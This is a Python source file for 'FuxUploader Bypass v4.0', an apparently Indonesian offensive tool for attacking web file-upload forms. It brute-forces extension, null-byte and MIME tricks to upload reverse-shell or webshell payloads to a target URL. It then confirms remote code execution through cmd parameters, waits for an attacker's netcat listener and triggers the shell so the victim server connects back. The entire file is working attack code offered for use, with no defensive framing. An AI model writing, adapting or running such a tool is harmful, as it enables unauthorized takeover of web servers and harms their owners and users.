#!/usr/bin/env python3
"""
FuxUploader Bypass v4.0 - Advanced File Upload Bypass Tool
Author: Modified for Indonesian Interface
Features:
- Auto reverse shell generation
- Stop on first successful upload
- Re-trigger mechanism for late listener setup
- Auto-save reports and shells
- Path auto-detection
"""

import requests
import os
import json
import time
import socket
from urllib.parse import urlparse, urljoin
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import init, Fore, Style

# Initialize colorama
init(autoreset=True)

# Import modules
from modules.obfuscator import FilenameObfuscator
from modules.payload_manager import PayloadManager
from modules.report_generator import ReportGenerator
from modules.post_exploit import PostExploit
from modules.reverse_shell import ReverseShellGenerator
from modules.path_detector import PathDetector

# Banner
BANNER = f"""{Fore.CYAN}
╔═══════════════════════════════════════════════╗
║   FuxUploader Bypass v4.0                     ║
║   Auto Reverse Shell + Stop on Success        ║
║   Indonesian Interface                        ║
╚═══════════════════════════════════════════════╝
{Style.RESET_ALL}"""

class UploadBypassV4:
    def __init__(self):
        self.session = requests.Session()
        self.verbose = 2  # Default: detail
        self.delay = 0.2  # Default: 0.2s
        self.threads = 5
        self.stop_on_success = True  # Default: ya
        
        # Target config
        self.target_url = ""
        self.file_param = "file"
        self.cookies = {}
        self.post_data = {}
        self.success_regex = "berhasil|success|uploaded"
        
        # Reverse shell config
        self.lhost = ""
        self.lport = 4444
        self.shell_type = "bash"  # bash, python, netcat, php, perl
        self.encoding = "plain"  # plain, base64, url
        
        # Auto-trigger config
        self.auto_trigger = True  # Default: ya
        self.retry_interval = 5  # 5s
        self.max_retries = 20
        
        # Results
        self.successful_uploads = []
        self.failed_uploads = []
        self.redirect_history = []
        
        # Modules
        self.obfuscator = FilenameObfuscator()
        self.payload_manager = PayloadManager()
        self.report_generator = None  # Will be initialized after target setup
        self.post_exploit = None  # Will be initialized after first success
        self.reverse_shell = None  # Will be initialized with config
        
        # Paths
        self.domain = ""
        self.report_path = ""
        self.shells_dir = "./output/shells/"
        self.obfuscation_level = 0
    
    def print_banner(self):
        """Print banner."""
        print(BANNER)
    
    def print_info(self, msg, level=0):
        """Print info message based on verbose level."""
        if self.verbose >= level:
            print(msg)
    
    def setup_target(self):
        """Interactive setup untuk target configuration."""
        print(f"\n{Fore.YELLOW}[1] KONFIGURASI TARGET{Style.RESET_ALL}")
        print("=" * 50)
        
        # URL
        self.target_url = input(f"{Fore.CYAN}[?] URL Upload (POST endpoint): {Style.RESET_ALL}").strip()
        
        # Extract domain for report folder
        parsed = urlparse(self.target_url)
        self.domain = parsed.netloc.replace(':', '_')
        self.report_path = f"./output/reports/{self.domain}.html"
        
        # Cookie
        cookie_input = input(f"{Fore.CYAN}[?] Cookie (optional, format: name=value; name2=value2): {Style.RESET_ALL}").strip()
        if cookie_input:
            for cookie in cookie_input.split(';'):
                if '=' in cookie:
                    name, value = cookie.strip().split('=', 1)
                    self.cookies[name] = value
        
        # File parameter name
        file_param_input = input(f"{Fore.CYAN}[?] Nama parameter file [file]: {Style.RESET_ALL}").strip()
        if file_param_input:
            self.file_param = file_param_input
        
        # POST data
        post_input = input(f"{Fore.CYAN}[?] POST data tambahan (optional, format: key=value&key2=value2): {Style.RESET_ALL}").strip()
        if post_input:
            for param in post_input.split('&'):
                if '=' in param:
                    key, value = param.split('=', 1)
                    self.post_data[key] = value
        
        # Success regex
        regex_input = input(f"{Fore.CYAN}[?] Regex sukses [berhasil|success|uploaded]: {Style.RESET_ALL}").strip()
        if regex_input:
            self.success_regex = regex_input
        
        # Initialize report generator dengan config
        config = {
            'url': self.target_url,
            'cookies': self.cookies,
            'inputName': self.file_param,
            'postData': self.post_data,
            'successRegex': self.success_regex,
            'threads': self.threads,
            'delay': self.delay,
            'obfuscationLevel': 0  # Will be set later
        }
        self.report_generator = ReportGenerator(config)
        
        print(f"\n{Fore.GREEN}[✓] Target configuration saved{Style.RESET_ALL}")
    
    def setup_reverse_shell(self):
        """Interactive setup untuk reverse shell configuration."""
        print(f"\n{Fore.YELLOW}[2] KONFIGURASI REVERSE SHELL{Style.RESET_ALL}")
        print("=" * 50)
        
        # LHOST
        self.lhost = input(f"{Fore.CYAN}[?] LHOST (IP attacker): {Style.RESET_ALL}").strip()
        
        # LPORT
        lport_input = input(f"{Fore.CYAN}[?] LPORT [4444]: {Style.RESET_ALL}").strip()
        if lport_input:
            self.lport = int(lport_input)
        
        # Shell type
        print(f"\n{Fore.CYAN}Shell Types:{Style.RESET_ALL}")
        print("  1. Bash")
        print("  2. Python")
        print("  3. Netcat")
        print("  4. PHP exec")
        print("  5. Perl")
        
        shell_choice = input(f"{Fore.CYAN}[?] Pilih shell type [1]: {Style.RESET_ALL}").strip()
        shell_map = {'1': 'bash', '2': 'python', '3': 'netcat', '4': 'php', '5': 'perl'}
        self.shell_type = shell_map.get(shell_choice, 'bash')
        
        # Encoding
        print(f"\n{Fore.CYAN}Encoding:{Style.RESET_ALL}")
        print("  1. Plain")
        print("  2. Base64")
        print("  3. URL encoded")
        
        encoding_choice = input(f"{Fore.CYAN}[?] Pilih encoding [1]: {Style.RESET_ALL}").strip()
        encoding_map = {'1': 'plain', '2': 'base64', '3': 'url'}
        self.encoding = encoding_map.get(encoding_choice, 'plain')
        
        # Initialize reverse shell generator
        self.reverse_shell = ReverseShellGenerator(
            lhost=self.lhost,
            lport=self.lport
        )
        
        print(f"\n{Fore.GREEN}[✓] Reverse shell configuration saved{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[!] Jangan lupa setup listener: nc -lvnp {self.lport}{Style.RESET_ALL}")
    
    def setup_bypass_options(self):
        """Interactive setup untuk bypass options."""
        print(f"\n{Fore.YELLOW}[3] KONFIGURASI BYPASS{Style.RESET_ALL}")
        print("=" * 50)
        
        # Obfuscation level
        print(f"\n{Fore.CYAN}Obfuscation Levels:{Style.RESET_ALL}")
        print("  0. None")
        print("  1. Random")
        print("  2. Legit")
        print("  3. DateTime")
        print("  4. Unicode")
        print("  5. All")
        
        obf_input = input(f"{Fore.CYAN}[?] Obfuscation level [0]: {Style.RESET_ALL}").strip()
        self.obfuscation_level = int(obf_input) if obf_input else 0
        
        # Threads
        threads_input = input(f"{Fore.CYAN}[?] Threads [5]: {Style.RESET_ALL}").strip()
        if threads_input:
            self.threads = int(threads_input)
        
        # Use default values for other options (no prompts)
        # Delay: 0.2s, Verbose: 2, Stop on success: True, Auto-trigger: True
        # Retry interval: 5s, Max retries: 20
        
        # Update report generator config dengan obfuscation level
        if self.report_generator:
            self.report_generator.config['obfuscationLevel'] = self.obfuscation_level
            self.report_generator.config['threads'] = self.threads
            self.report_generator.config['delay'] = self.delay
        
        print(f"\n{Fore.GREEN}[✓] Bypass configuration saved{Style.RESET_ALL}")
    
    def load_techniques(self):
        """Load bypass techniques from techniques.json."""
        try:
            with open('techniques.json', 'r') as f:
                techniques = json.load(f)
                # techniques.json is already an array
                if isinstance(techniques, list):
                    return techniques
                # Fallback if it's an object with 'techniques' key
                return techniques.get('techniques', [])
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error loading techniques: {str(e)}{Style.RESET_ALL}", 0)
            return []
    
    def load_templates(self):
        """Load payload templates from templates.json."""
        try:
            with open('templates.json', 'r') as f:
                templates = json.load(f)
                return templates if isinstance(templates, list) else []
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error loading templates: {str(e)}{Style.RESET_ALL}", 0)
            return []
    
    def load_mime_types(self):
        """Load MIME types from mimeTypes.basic."""
        mime_map = {}
        try:
            with open('mimeTypes.basic', 'r') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    parts = line.split()
                    if len(parts) >= 2:
                        mime = parts[0]
                        for ext in parts[1:]:
                            mime_map[ext] = mime
            return mime_map
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error loading MIME types: {str(e)}{Style.RESET_ALL}", 0)
            return {}
    
    def get_mime(self, mime_map, extension):
        """Get MIME type for extension."""
        return mime_map.get(extension.lstrip('.'), 'application/octet-stream')
    
    def generate_payloads(self):
        """Generate reverse shell payloads."""
        # Generate shell payload
        shell_payload = self.reverse_shell.generate(self.shell_type, self.encoding)
        
        # Save to file for reference
        os.makedirs(self.shells_dir, exist_ok=True)
        shell_filename = f"{self.domain}_{self.shell_type}_{int(time.time())}.txt"
        shell_path = os.path.join(self.shells_dir, shell_filename)
        
        # Check if payload is bytes or string
        if isinstance(shell_payload, bytes):
            with open(shell_path, 'wb') as f:
                f.write(shell_payload)
        else:
            with open(shell_path, 'w') as f:
                f.write(shell_payload)
        
        self.print_info(f"{Fore.GREEN}[✓] Shell saved to: {shell_path}{Style.RESET_ALL}", 1)
        
        return shell_payload
    
    def upload_file(self, filename, content, mime_type, technique_name):
        """Upload file with given technique."""
        try:
            # Delay
            if self.delay > 0:
                time.sleep(self.delay)
            
            # Prepare files
            files = {
                self.file_param: (filename, content, mime_type)
            }
            
            # Prepare data
            data = self.post_data.copy()
            
            self.print_info(f"{Fore.CYAN}[→] Trying: {filename} ({technique_name}){Style.RESET_ALL}", 2)
            
            # Send request
            response = self.session.post(
                self.target_url,
                files=files,
                data=data,
                cookies=self.cookies,
                allow_redirects=False,
                timeout=10
            )
            
            # Handle redirects
            redirect_chain = []
            current_response = response
            
            while current_response.status_code in [301, 302, 303, 307, 308]:
                location = current_response.headers.get('Location', '')
                redirect_chain.append({
                    'status': current_response.status_code,
                    'location': location
                })
                
                # Follow redirect
                if location:
                    next_url = urljoin(self.target_url, location)
                    current_response = self.session.get(next_url, allow_redirects=False, timeout=10)
                else:
                    break
            
            final_response = current_response
            
            # Check success
            import re
            success = False
            
            if re.search(self.success_regex, final_response.text, re.IGNORECASE):
                success = True
            elif final_response.status_code in [200, 201]:
                # Additional check for common success indicators
                if any(indicator in final_response.text.lower() for indicator in ['berhasil', 'success', 'uploaded', 'file uploaded']):
                    success = True
            
            result = {
                'filename': filename,
                'technique': technique_name,
                'status_code': final_response.status_code,
                'success': success,
                'redirects': redirect_chain,
                'response_text': final_response.text[:500]  # First 500 chars
            }
            
            return result
            
        except Exception as e:
            self.print_info(f"{Fore.RED}[✗] Error: {str(e)}{Style.RESET_ALL}", 2)
            return {
                'filename': filename,
                'technique': technique_name,
                'success': False,
                'error': str(e)
            }
    
    def detect_upload_path(self, filename, response_text=None):
        """Detect upload path menggunakan PathDetector."""
        self.print_info(f"\n{Fore.YELLOW}[*] Detecting upload path...{Style.RESET_ALL}", 1)
        
        detector = PathDetector(self.target_url, session=self.session, verbose=self.verbose)
        success, path, url = detector.detect_path(filename, response_text)
        
        if success:
            self.print_info(f"{Fore.GREEN}[✓] Path detected: {url}{Style.RESET_ALL}", 0)
            return url
        else:
            self.print_info(f"{Fore.YELLOW}[!] Path not detected, manual access may be needed{Style.RESET_ALL}", 0)
            return None
    
    def verify_rce(self, shell_url):
        """
        Verify code execution dengan test request.
        Cek apakah file bisa execute code (bukan just static file).
        """
        if not shell_url:
            return False
        
        try:
            self.print_info(f"{Fore.CYAN}[→] Verifying code execution...{Style.RESET_ALL}", 1)
            
            # Test 1: Check if phpinfo() works (if PHP file)
            if shell_url.endswith('.php') or '.php' in shell_url:
                # Try accessing with cmd parameter
                test_url = f"{shell_url}?cmd=echo%20RCE_TEST_OK"
                response = self.session.get(test_url, timeout=5)
                
                # Check for execution indicators
                if 'RCE_TEST_OK' in response.text:
                    self.print_info(f"{Fore.GREEN}[✓] Code execution verified! (echo test){Style.RESET_ALL}", 0)
                    return True
                
                # Check for phpinfo indicators
                if 'PHP Version' in response.text or 'phpinfo()' in response.text:
                    self.print_info(f"{Fore.GREEN}[✓] Code execution verified! (phpinfo){Style.RESET_ALL}", 0)
                    return True
                
                # Check for shell indicators
                if any(indicator in response.text.lower() for indicator in ['shell', 'cmd', 'command', 'exec', 'system']):
                    self.print_info(f"{Fore.GREEN}[✓] Code execution likely! (shell indicators found){Style.RESET_ALL}", 0)
                    return True
            
            # If we get here, might be static file or blocked
            self.print_info(f"{Fore.YELLOW}[!] Code execution not verified (might be static file){Style.RESET_ALL}", 1)
            return False
            
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error verifying RCE: {str(e)}{Style.RESET_ALL}", 1)
            return False
    
    def check_listener_ready(self):
        """Check if listener is ready on LHOST:LPORT."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((self.lhost, self.lport))
            sock.close()
            
            # Port open = listener ready
            return result == 0
            
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error checking listener: {str(e)}{Style.RESET_ALL}", 2)
            return False
    
    def trigger_shell(self, shell_url):
        """Trigger shell by accessing URL dengan multiple methods."""
        try:
            self.print_info(f"{Fore.CYAN}[→] Triggering shell: {shell_url}{Style.RESET_ALL}", 1)
            
            # Method 1: Simple GET request
            try:
                response = self.session.get(shell_url, timeout=5)
                if response.status_code == 200:
                    self.print_info(f"{Fore.GREEN}[✓] Shell triggered (GET request){Style.RESET_ALL}", 1)
                    return True
            except requests.exceptions.Timeout:
                # Timeout bisa berarti shell berhasil (hanging connection)
                self.print_info(f"{Fore.GREEN}[✓] Shell triggered (timeout - possible reverse connection){Style.RESET_ALL}", 1)
                return True
            except requests.exceptions.ConnectionError:
                # Connection error juga bisa berarti berhasil
                self.print_info(f"{Fore.GREEN}[✓] Shell triggered (connection reset - possible reverse connection){Style.RESET_ALL}", 1)
                return True
            
            # Method 2: Try with cmd parameter (for webshells)
            try:
                cmd_url = f"{shell_url}?cmd=id"
                response = self.session.get(cmd_url, timeout=5)
                if response.status_code == 200:
                    self.print_info(f"{Fore.GREEN}[✓] Shell triggered (with cmd parameter){Style.RESET_ALL}", 1)
                    return True
            except:
                pass
            
            # Method 3: Try POST request
            try:
                response = self.session.post(shell_url, data={'cmd': 'id'}, timeout=5)
                if response.status_code == 200:
                    self.print_info(f"{Fore.GREEN}[✓] Shell triggered (POST request){Style.RESET_ALL}", 1)
                    return True
            except:
                pass
            
            self.print_info(f"{Fore.YELLOW}[!] Shell trigger returned unexpected response{Style.RESET_ALL}", 1)
            return False
                
        except Exception as e:
            self.print_info(f"{Fore.RED}[!] Error triggering shell: {str(e)}{Style.RESET_ALL}", 1)
            return False
    
    def auto_trigger_with_retry(self, shell_url):
        """Auto-trigger shell dengan retry mechanism."""
        if not self.auto_trigger:
            return False
        
        print(f"\n{Fore.YELLOW}[*] AUTO-TRIGGER SHELL{Style.RESET_ALL}")
        print("=" * 50)
        
        # Check if listener ready
        if self.check_listener_ready():
            self.print_info(f"{Fore.GREEN}[✓] Listener ready on {self.lhost}:{self.lport}{Style.RESET_ALL}", 0)
            return self.trigger_shell(shell_url)
        
        # Listener not ready, retry loop
        self.print_info(f"{Fore.YELLOW}[!] Listener tidak terdeteksi pada {self.lhost}:{self.lport}{Style.RESET_ALL}", 0)
        self.print_info(f"{Fore.CYAN}[*] Setup listener sekarang: nc -lvnp {self.lport}{Style.RESET_ALL}", 0)
        
        print(f"\n{Fore.CYAN}Pilihan:{Style.RESET_ALL}")
        print("  1. Retry sekarang")
        print("  2. Auto-retry (cek setiap {}s, max {} attempts)".format(self.retry_interval, self.max_retries))
        print("  3. Tunggu listener siap")
        print("  4. Trigger manual nanti")
        print("  5. Skip")
        
        choice = input(f"{Fore.CYAN}[?] Pilih [2]: {Style.RESET_ALL}").strip()
        
        if choice == '1':
            # Retry now
            return self.trigger_shell(shell_url)
        
        elif choice == '3':
            # Wait for listener
            print(f"{Fore.YELLOW}[*] Menunggu listener siap...{Style.RESET_ALL}")
            while True:
                if self.check_listener_ready():
                    self.print_info(f"{Fore.GREEN}[✓] Listener detected!{Style.RESET_ALL}", 0)
                    return self.trigger_shell(shell_url)
                time.sleep(2)
        
        elif choice == '4':
            # Manual trigger
            print(f"{Fore.CYAN}[*] Akses URL ini untuk trigger shell:{Style.RESET_ALL}")
            print(f"    {shell_url}")
            return False
        
        elif choice == '5':
            # Skip
            return False
        
        else:
            # Auto-retry (default)
            print(f"{Fore.YELLOW}[*] Auto-retry enabled (interval: {self.retry_interval}s, max: {self.max_retries}){Style.RESET_ALL}")
            
            for attempt in range(1, self.max_retries + 1):
                print(f"{Fore.CYAN}[{attempt}/{self.max_retries}] Checking listener...{Style.RESET_ALL}", end=' ')
                
                if self.check_listener_ready():
                    print(f"{Fore.GREEN}READY!{Style.RESET_ALL}")
                    return self.trigger_shell(shell_url)
                else:
                    print(f"{Fore.YELLOW}Not ready{Style.RESET_ALL}")
                
                if attempt < self.max_retries:
                    time.sleep(self.retry_interval)
            
            print(f"{Fore.RED}[✗] Max retries reached, listener not detected{Style.RESET_ALL}")
            print(f"{Fore.CYAN}[*] Akses URL ini untuk trigger shell manual:{Style.RESET_ALL}")
            print(f"    {shell_url}")
            return False
    
    def run_bypass(self):
        """Main bypass logic."""
        print(f"\n{Fore.YELLOW}[*] STARTING BYPASS...{Style.RESET_ALL}")
        print("=" * 50)
        
        # Load resources
        techniques = self.load_techniques()
        templates = self.load_templates()
        mime_map = self.load_mime_types()
        
        if not techniques:
            print(f"{Fore.RED}[!] No techniques loaded{Style.RESET_ALL}")
            return
        
        if not templates:
            print(f"{Fore.YELLOW}[!] No templates loaded, using reverse shell only{Style.RESET_ALL}")
            templates = [{'templateName': 'reverse_shell', 'nastyExt': 'php', 'extVariants': ['php5', 'phtml', 'pht']}]
        
        self.print_info(f"{Fore.GREEN}[✓] Loaded {len(techniques)} techniques{Style.RESET_ALL}", 1)
        self.print_info(f"{Fore.GREEN}[✓] Loaded {len(templates)} templates{Style.RESET_ALL}", 1)
        
        # Valid legit extensions
        legit_extensions = ['jpg', 'jpeg', 'png', 'gif', 'pdf', 'txt', 'doc', 'zip']
        
        # Prepare tasks
        tasks = []
        
        for template in templates:
            template_name = template.get('templateName', 'unknown')
            nasty_ext = template.get('nastyExt', 'php')
            ext_variants = [nasty_ext] + template.get('extVariants', [])
            
            # Generate or load payload
            if template_name == 'reverse_shell':
                payload = self.generate_payloads()
            else:
                # Load template file
                template_file = template.get('filename', 'template.php')
                try:
                    with open(f'payloads/{template_file}', 'rb') as f:
                        payload = f.read()
                except:
                    # Fallback to reverse shell
                    payload = self.generate_payloads()
            
            # Generate combinations
            for legit_ext in legit_extensions:
                legit_mime = self.get_mime(mime_map, legit_ext)
                
                for technique in techniques:
                    for nasty_variant in ext_variants:
                        # Generate base filename
                        if self.obfuscation_level == 0:
                            base_name = 'shell'
                        elif self.obfuscation_level == 1:
                            base_name = self.obfuscator._random()
                        elif self.obfuscation_level == 2:
                            base_name = self.obfuscator._legit()
                        elif self.obfuscation_level == 3:
                            base_name = self.obfuscator._datetime()
                        elif self.obfuscation_level == 4:
                            base_name = self.obfuscator._unicode()
                        elif self.obfuscation_level == 5:
                            # For level 5, we'll do one iteration and break after
                            base_name = self.obfuscator._legit()
                        else:
                            base_name = 'shell'
                        
                        # Process suffix from technique
                        suffix = technique.get('suffix', '.php')
                        suffix = suffix.replace('$legitExt$', legit_ext).replace('$nastyExt$', nasty_variant)
                        suffix = suffix.replace('%00', '\x00')  # Decode null byte
                        
                        filename = f"{base_name}{suffix}"
                        
                        # Determine MIME type
                        if technique.get('mime') == 'legit':
                            mime = legit_mime
                        else:
                            mime = self.get_mime(mime_map, nasty_variant)
                        
                        tech_name = f"{template_name}_{technique.get('mime')}_{suffix}"
                        
                        tasks.append((filename, payload, mime, tech_name))
        
        self.print_info(f"{Fore.GREEN}[✓] Prepared {len(tasks)} upload attempts{Style.RESET_ALL}", 1)
        
        # Execute uploads with threading
        success_found = False
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = {executor.submit(self.upload_file, *task): task for task in tasks}
            
            for future in as_completed(futures):
                if success_found and self.stop_on_success:
                    # Cancel remaining tasks
                    for f in futures:
                        f.cancel()
                    break
                
                result = future.result()
                
                if result.get('success'):
                    self.successful_uploads.append(result)
                    self.print_info(f"{Fore.GREEN}[✓] SUCCESS: {result['filename']}{Style.RESET_ALL}", 0)
                    
                    if self.stop_on_success:
                        success_found = True
                        self.print_info(f"{Fore.YELLOW}[!] Stop on success enabled, stopping...{Style.RESET_ALL}", 0)
                        
                        # Detect upload path dengan response text
                        response_text = result.get('response_text', '')
                        shell_url = self.detect_upload_path(result['filename'], response_text)
                        
                        if shell_url:
                            result['shell_url'] = shell_url
                            
                            # Verify RCE
                            rce_success = self.verify_rce(shell_url)
                            result['code_exec'] = rce_success
                            
                            if rce_success:
                                self.print_info(f"{Fore.GREEN}[✓] RCE CONFIRMED!{Style.RESET_ALL}", 0)
                                
                                # Auto-trigger shell
                                if self.auto_trigger:
                                    trigger_success = self.auto_trigger_with_retry(shell_url)
                                    result['triggered'] = trigger_success
                            else:
                                self.print_info(f"{Fore.YELLOW}[!] File uploaded but RCE not confirmed{Style.RESET_ALL}", 0)
                                self.print_info(f"{Fore.CYAN}[*] Try manual access: {shell_url}{Style.RESET_ALL}", 0)
                        
                        break
                else:
                    self.failed_uploads.append(result)
                    if 'error' in result:
                        self.print_info(f"{Fore.RED}[✗] FAILED: {result['filename']} - {result['error']}{Style.RESET_ALL}", 2)
                    else:
                        self.print_info(f"{Fore.RED}[✗] FAILED: {result['filename']}{Style.RESET_ALL}", 2)
        
        # Summary
        print(f"\n{Fore.YELLOW}[*] BYPASS COMPLETE{Style.RESET_ALL}")
        print("=" * 50)
        print(f"{Fore.GREEN}[✓] Successful uploads: {len(self.successful_uploads)}{Style.RESET_ALL}")
        print(f"{Fore.RED}[✗] Failed uploads: {len(self.failed_uploads)}{Style.RESET_ALL}")
        
        # Save report
        if self.successful_uploads or self.failed_uploads:
            self.save_report()
    
    def save_report(self):
        """Save HTML report."""
        self.print_info(f"\n{Fore.YELLOW}[*] Generating report...{Style.RESET_ALL}", 1)
        
        # Prepare report data
        report_data = {
            'target_url': self.target_url,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
            'total_attempts': len(self.successful_uploads) + len(self.failed_uploads),
            'success_count': len(self.successful_uploads),
            'fail_count': len(self.failed_uploads),
            'rce_count': 0,  # Will be updated if RCE tested
            'duration': 'N/A',
            'http_requests': len(self.successful_uploads) + len(self.failed_uploads),
            'successful': self.successful_uploads,
            'failed': self.failed_uploads,
            'entry_points': [],  # Will be populated if shells are accessible
            'shell_config': {
                'lhost': self.lhost,
                'lport': self.lport,
                'shell_type': self.shell_type,
                'encoding': self.encoding
            }
        }
        
        # Generate report
        os.makedirs(os.path.dirname(self.report_path), exist_ok=True)
        self.report_generator.generate(report_data, self.report_path)
        
        self.print_info(f"{Fore.GREEN}[✓] Report saved to: {self.report_path}{Style.RESET_ALL}", 0)
        
        # Save shell info JSON
        shell_info_path = os.path.join(self.shells_dir, f"{self.domain}_info.json")
        with open(shell_info_path, 'w') as f:
            json.dump(report_data, f, indent=2)
        
        self.print_info(f"{Fore.GREEN}[✓] Shell info saved to: {shell_info_path}{Style.RESET_ALL}", 1)
    
    def run(self):
        """Main entry point."""
        self.print_banner()
        
        # Setup
        self.setup_target()
        self.setup_reverse_shell()
        self.setup_bypass_options()
        
        # Confirm
        print(f"\n{Fore.YELLOW}[*] CONFIGURATION SUMMARY{Style.RESET_ALL}")
        print("=" * 50)
        print(f"Target URL: {self.target_url}")
        print(f"File param: {self.file_param}")
        print(f"Cookies: {len(self.cookies)} cookie(s)")
        print(f"POST data: {len(self.post_data)} field(s)")
        print(f"Shell: {self.shell_type} ({self.encoding})")
        print(f"LHOST: {self.lhost}")
        print(f"LPORT: {self.lport}")
        print(f"Obfuscation: Level {self.obfuscation_level}")
        print(f"Threads: {self.threads}")
        print(f"Delay: {self.delay}s")
        print(f"Verbose: {self.verbose}")
        print(f"Stop on success: {self.stop_on_success}")
        print(f"Auto-trigger: {self.auto_trigger}")
        
        confirm = input(f"\n{Fore.CYAN}[?] Mulai bypass? (y/n): {Style.RESET_ALL}").strip().lower()
        
        if confirm == 'y':
            self.run_bypass()
        else:
            print(f"{Fore.YELLOW}[!] Bypass cancelled{Style.RESET_ALL}")

def main():
    try:
        bypass = UploadBypassV4()
        bypass.run()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Interrupted by user{Style.RESET_ALL}")
    except Exception as e:
        print(f"\n{Fore.RED}[!] Error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
